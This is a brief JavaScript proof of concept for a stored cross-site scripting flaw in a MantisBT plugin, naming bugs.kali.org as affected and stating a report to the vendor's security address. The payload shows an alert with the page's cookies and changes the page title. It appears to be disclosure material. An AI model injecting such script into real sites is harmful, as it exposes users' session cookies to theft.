// PoC for stored XSS in MantisBT plugin SearchRelatedIssue
// Affects bugs.kali.org. Reporting to security@offsec.com.
alert('XSS PWNED on ' + location.host + ' by superhero1337\n\ndocument.cookie:\n' + document.cookie);
document.title = '🔥 XSS-PWNED';
